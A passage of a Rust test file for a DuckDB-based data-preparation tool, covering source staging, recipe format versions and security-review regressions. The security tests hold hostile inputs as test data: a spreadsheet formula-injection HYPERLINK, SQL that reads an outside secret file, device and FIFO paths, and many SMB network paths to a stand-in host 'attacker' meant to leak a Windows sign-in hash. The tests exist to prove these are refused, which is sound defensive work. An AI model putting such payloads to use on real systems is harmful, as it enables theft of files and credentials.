            ("paid".to_string(), "BOOLEAN".to_string()),
            ("code".to_string(), "VARCHAR".to_string()),
        ]
    );
    let out = rows(&s, &r, At::End);
    assert_eq!(
        col(&out, "region"),
        vec![v("North"), v("South"), v("North")]
    );
    // Loaded once: nothing to do until the file changes.
    assert!(
        stage_sources(&s, &r, &mut tables, false)
            .unwrap()
            .is_empty()
    );
    // A full run reads the same rows.
    let dest = f.root.join("joined.csv");
    let run = run_to_file(&s, &r, &dest, ExportFormat::Csv, false).unwrap();
    assert_eq!(run.rows, 3);
    // A missing sheet is reported on the source.
    let mut bad = r.clone();
    bad.input.sheet = "nope".into();
    let e = stage_sources(&s, &bad, &mut tables, false).unwrap_err();
    assert!(e.to_string().contains("no sheet \"nope\""), "{e}");

    // A database table as an extra source, read once and again on reload.
    let mut r = recipe(&f, vec![]);
    r.sources.push(Source {
        id: "acc".into(),
        name: "accounts".into(),
        table: Some(TableSource {
            connection_id: "c1".into(),
            database: "app".into(),
            schema: Some("public".into()),
            name: "accounts".into(),
        }),
        ..Default::default()
    });
    assert!(
        stage_sources(&s, &r, &mut tables, false)
            .unwrap()
            .is_empty()
    );
    assert_eq!(tables.reads, 0, "unused sources are not read");
    r.steps = vec![step(
        0,
        StepKind::Join {
            source: "acc".into(),
            kind: JoinKind::Inner,
            on: vec![JoinKey {
                left: "customer_id".into(),
                right: "id".into(),
            }],
            prefix: "acc_".into(),
        },
    )];
    let loaded = stage_sources(&s, &r, &mut tables, false).unwrap();
    assert_eq!(loaded[0].name, "accounts");
    assert_eq!(tables.reads, 1);
    stage_sources(&s, &r, &mut tables, false).unwrap();
    assert_eq!(tables.reads, 1, "a copy is kept until reloaded");
    stage_sources(&s, &r, &mut tables, true).unwrap();
    assert_eq!(tables.reads, 2);
    let out = rows(&s, &r, At::End);
    assert_eq!(out.len(), 6, "orders of customers 10, 11 and 12");
    assert!(col(&out, "acc_balance").contains(&v("5.5")));
    assert!(col(&out, "acc_balance").contains(&None));

    // A failing read leaves the recipe's source with the error.
    let mut missing = r.clone();
    missing
        .sources
        .last_mut()
        .unwrap()
        .table
        .as_mut()
        .unwrap()
        .name = "gone".into();
    let e = stage_sources(&s, &missing, &mut tables, false).unwrap_err();
    assert_eq!(e.to_string(), "accounts: no table gone");
    let failed = source_failed(&missing, e.to_string());
    assert_eq!(failed.len(), 2);
    assert!(failed[1].blocked);
}

#[test]
fn new_sources_need_format_2_and_older_recipes_stay_format_1() {
    let f = fixture();
    let dir = tempfile::tempdir().unwrap();
    let plain = recipe(&f, vec![]);
    assert_eq!(plain.required_format(), 1);
    let path = save_recipe(dir.path(), &plain).unwrap();
    let json: serde_json::Value = serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
    assert_eq!(json["format"], 1);
    assert!(json["input"].get("sheet").is_none() && json["input"].get("table").is_none());

    let mut with_sheet = plain.clone();
    with_sheet.input.sheet = "orders".into();
    assert_eq!(with_sheet.required_format(), 2);
    let path = save_recipe(dir.path(), &with_sheet).unwrap();
    let back = load_recipe(&path).unwrap();
    assert_eq!(back.format, 2);
    assert_eq!(back.input.sheet, "orders");

    // A format this version does not know is refused rather than half read.
    let mut json: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
    json["format"] = 3.into();
    std::fs::write(&path, serde_json::to_vec(&json).unwrap()).unwrap();
    assert!(load_recipe(&path).is_err());
}

/// Security review 2026-12-20 (HDS-073): a recipe file that is a symlink to
/// a device is refused, not read without end.
#[cfg(unix)]
#[test]
fn a_recipe_that_is_not_a_regular_file_is_refused() {
    let dir = tempfile::tempdir().unwrap();
    let link = dir.path().join("zero.hdr.json");
    std::os::unix::fs::symlink("/dev/zero", &link).unwrap();
    assert!(load_recipe(&link).is_err());
}

/// A recipe file larger than the limit is refused (on every platform; the
/// device link above is Unix only).
#[test]
fn a_recipe_file_over_the_size_limit_is_refused() {
    let dir = tempfile::tempdir().unwrap();
    let big = dir.path().join("big.hdr.json");
    std::fs::write(
        &big,
        vec![b' '; (hds_prep::store::MAX_FILE_BYTES + 1) as usize],
    )
    .unwrap();
    assert!(load_recipe(&big).is_err());
}

#[test]
fn a_sheet_longer_than_one_page_is_read_whole() {
    use rust_xlsxwriter::Workbook as XlsxWriter;
    let f = fixture();
    let mut wb = XlsxWriter::new();
    let sheet = wb.add_worksheet().set_name("big").unwrap();
    sheet.write_string(0, 0, "n").unwrap();
    for r in 1..=25_000u32 {
        sheet.write_number(r, 0, f64::from(r)).unwrap();
    }
    let path = f.root.join("big.xlsx");
    wb.save(&path).unwrap();
    let s = session();
    let r = Recipe::new(
        "big",
        "Big",
        Source {
            id: "in".into(),
            name: "big sheet".into(),
            path: path.display().to_string(),
            sheet: "big".into(),
            ..Default::default()
        },
    );
    let loaded = stage_sources(&s, &r, &mut FakeTables { reads: 0 }, false).unwrap();
    assert_eq!(loaded[0].rows, 25_000, "every row of the sheet is staged");
}

#[test]
fn csv_runs_mark_text_that_starts_like_a_formula() {
    // A calculated column (or a shared file) yields text a spreadsheet
    // would run; the amounts stay numbers (HDS-091 item 3, F54).
    let f = fixture();
    let s = session();
    let r = recipe(
        &f,
        vec![
            StepKind::Calculated {
                name: "link".into(),
                expression: "'=HYPERLINK(\"https://x.example/?\"&B2)'".into(),
            },
            StepKind::Calculated {
                name: "neg".into(),
                expression: "-amount".into(),
            },
        ],
    );
    let dest = f.root.join("formulas.csv");
    let out = run_to_file(&s, &r, &dest, ExportFormat::Csv, false).unwrap();
    assert!(out.written);
    let text = std::fs::read_to_string(&dest).unwrap();
    let first = text.lines().nth(1).unwrap();
    assert!(
        first.ends_with(",\"'=HYPERLINK(\"\"https://x.example/?\"\"&B2)\",-120.5"),
        "{first}"
    );

    // Turned off, the text is written as it is.
    let raw = f.root.join("raw.csv");
    run_to_file_with(
        &s,
        &r,
        &raw,
        ExportFormat::Csv,
        false,
        hds_file_engine::export::ExportOptions::RAW,
    )
    .unwrap();
    let text = std::fs::read_to_string(&raw).unwrap();
    assert!(
        text.lines()
            .nth(1)
            .unwrap()
            .ends_with(",\"=HYPERLINK(\"\"https://x.example/?\"\"&B2)\",-120.5"),
        "{text}"
    );
}

/// F62: a recipe from a shared project that names its format (so `detect`
/// is skipped) and points at a FIFO or a link to a device must be refused
/// before DuckDB is asked to read it; otherwise opening the recipe blocks
/// the worker for ever.
#[cfg(unix)]
#[test]
fn sources_that_are_pipes_or_devices_are_refused_without_blocking() {
    use std::sync::mpsc;
    use std::time::Duration;

    let f = fixture();
    let fifo = f.root.join("piped.csv");
    let ok = std::process::Command::new("mkfifo")
        .arg(&fifo)
        .status()
        .expect("mkfifo")
        .success();
    assert!(ok, "mkfifo failed");
    let mut targets = vec![("FIFO", fifo.display().to_string())];
    if Path::new("/dev/ptmx").exists() {
        let link = f.root.join("device.csv");
        std::os::unix::fs::symlink("/dev/ptmx", &link).expect("symlink");
        targets.push(("link to /dev/ptmx", link.display().to_string()));
    }
    for (what, path) in targets {
        for format in ["csv", "tsv", "parquet", "json", "jsonl"] {
            let mut input = source("in", "orders", &path);
            input.format = format.into();
            let r = Recipe::new("r1", "Orders", input);
            assert!(
                compile(&r, None).is_err(),
                "{what} with format {format}: compile refuses it"
            );
            let (tx, rx) = mpsc::channel();
            let recipe = r.clone();
            std::thread::spawn(move || {
                let s = session();
                let _ = tx.send(analyze(&s, &recipe));
            });
            let states = rx
                .recv_timeout(Duration::from_secs(5))
                .unwrap_or_else(|_| panic!("{what} with format {format}: analyze blocked"));
            let error = states[0].error.clone().unwrap_or_default();
            assert!(
                error.contains("not a regular file"),
                "{what} with format {format}: {error}"
            );
        }
    }
}

/// F23, F26, F30: a SQL step or a calculated column from a shared recipe
/// may not make DuckDB open a file the recipe does not name as a source:
/// not a local secret, and not a network share (on Windows an SMB sign-in
/// that sends the user's hash). The recipe's own sources still work, and so
/// do runs to a file.
#[test]
fn recipe_sql_can_open_only_the_recipe_sources() {
    let f = fixture();
    let outside = tempfile::tempdir().unwrap();
    let secret = outside.path().join("approval.key");
    std::fs::write(&secret, "top secret\n").unwrap();
    let lit = |p: &str| format!("'{}'", p.replace('\'', "''"));
    let secret_lit = lit(&secret.display().to_string());
    let readers = [
        format!("read_text({secret_lit})"),
        format!("read_csv_auto({secret_lit})"),
        format!(
            "read_text({})",
            lit(&if cfg!(windows) {
                format!("//./{}", secret.display())
            } else {
                format!("/{}", secret.display())
            })
        ),
        format!("glob({})", lit(&format!("{}/*", outside.path().display()))),
        format!("query_table({secret_lit})"),
        format!("query('SELECT * FROM read_text(''{}'')')", secret.display()),
    ];
    let s = session();
    for reader in &readers {
        let kinds = [
            StepKind::Sql {
                query: format!("SELECT input.*, t.* FROM input, {reader} AS t"),
            },
            StepKind::Calculated {
                name: "leak".into(),
                expression: format!("(SELECT count(*) FROM {reader})"),
            },
        ];
        for kind in kinds {
            let r = recipe(&f, vec![kind.clone()]);
            let states = analyze(&s, &r);
            let last = states.last().unwrap();
            assert!(last.error.is_some(), "{kind:?} was allowed: {states:?}");
            assert!(preview(&s, &r, At::End, 10).is_err(), "{kind:?}");
            let fresh = session();
            assert!(preview(&fresh, &r, At::End, 10).is_err(), "{kind:?}");
        }
    }
    // The recipe's own file sources (input, join, union) still read, and the
    // whole recipe still runs to a file.
    let r = recipe(
        &f,
        vec![
            StepKind::Sql {
                query: format!(
                    "SELECT * FROM input WHERE customer_id IN (SELECT id FROM read_csv_auto({}))",
                    lit(&f.customers)
                ),
            },
            StepKind::Calculated {
                name: "double".into(),
                expression: "amount * 2".into(),
            },
        ],
    );
    assert!(
        analyze(&s, &r).iter().all(|st| st.error.is_none()),
        "{:?}",
        analyze(&s, &r)
    );
    assert_eq!(rows(&s, &r, At::End).len(), 6);
    let dest = outside.path().join("out.csv");
    let out = run_to_file(&s, &r, &dest, ExportFormat::Csv, false).unwrap();
    assert!(out.written);
    assert_eq!(out.rows, 6);
    assert!(std::fs::read_to_string(&dest).unwrap().contains("double"));
    // The session the caller passed is not confined: SQL Studio still
    // reads any local file the user names.
    assert!(
        s.run(&format!("SELECT * FROM read_text({secret_lit})"), 1)
            .is_ok()
    );
}

/// HDS-088 on Windows: DuckDB looks a path up (an SMB sign-in for
/// `\\host\share`) before its own file allowlist refuses it, so a network
/// path in a recipe's SQL step or calculated column must be refused before
/// DuckDB binds the query. The refusal is this app's own message, not
/// DuckDB's "disabled by configuration", which would mean DuckDB already
/// saw the path.
#[test]
fn network_paths_in_recipe_sql_are_refused_before_duckdb_sees_them() {
    let f = fixture();
    let readers = [
        r"read_text('\\attacker\share\x')".to_string(),
        "read_text('//attacker/share/x')".to_string(),
        r"read_csv_auto(['local.csv', '\\?\UNC\attacker\share\x.csv'])".to_string(),
        r"'\??\UNC\attacker\share\x.csv'".to_string(),
        "read_text(concat('//attacker', '/share/x'))".to_string(),
        "read_text('//attacker/share/' || 'x')".to_string(),
        "query_table('t')".to_string(),
        "query('SELECT 1')".to_string(),
        // A qualified name DuckDB cannot find is joined with '.' and read
        // as a file: `"//attacker/share/x".csv` is //attacker/share/x.csv.
        r#""//attacker/share/x".csv"#.to_string(),
        r#""\\attacker\share\x".csv"#.to_string(),
        r#""//attacker/share/x"."csv""#.to_string(),
        r#""//attacker/share/x".c.csv"#.to_string(),
        r#"memory."//attacker/share/x".csv"#.to_string(),
        r#""//attacker".share.x.parquet"#.to_string(),
    ];
    let s = session();
    for reader in &readers {
        for kind in [
            StepKind::Sql {
                query: format!("SELECT input.*, t.* FROM input, {reader} AS t"),
            },
            StepKind::Calculated {
                name: "leak".into(),
                expression: format!("(SELECT count(*) FROM {reader})"),
            },
        ] {
            let r = recipe(&f, vec![kind.clone()]);
            let states = analyze(&s, &r);
            let message = states
                .last()
                .and_then(|st| st.error.clone())
                .unwrap_or_else(|| panic!("{kind:?} was allowed: {states:?}"));
            assert!(
                !message.contains("disabled by configuration"),
                "{kind:?}: DuckDB saw the path: {message}"
            );
            assert!(
                message.contains("only files on this computer's own disks")
                    || message.contains("computed when it runs")
                    || message.contains("SQL or a table name held in text"),
                "{kind:?}: {message}"
            );
            for e in [
                preview(&s, &r, At::End, 10).expect_err("preview"),
                preview(&session(), &r, At::End, 10).expect_err("fresh preview"),
            ] {
                assert!(
                    !e.to_string().contains("disabled by configuration"),
                    "{kind:?}: {e}"
                );
            }
            let count = count_rows(&s, &r, At::End).expect_err("count");
            assert!(
                !count.to_string().contains("disabled by configuration"),
                "{count}"
            );
        }
    }
    // Text that only looks like a path in a filter value or a calculated
    // column is data, not a file: it still works.
    let r = recipe(
        &f,
        vec![
            StepKind::Calculated {
                name: "link".into(),
                expression: r"'\\server\share\' || customer_id::VARCHAR".into(),
            },
            StepKind::Sql {
                query: "SELECT * FROM input WHERE link <> 'https://example.com' AND link NOT LIKE '//%'".into(),
            },
        ],
    );
    let states = analyze(&s, &r);
    assert!(states.iter().all(|st| st.error.is_none()), "{states:?}");
    assert_eq!(rows(&s, &r, At::End).len(), 7);
}
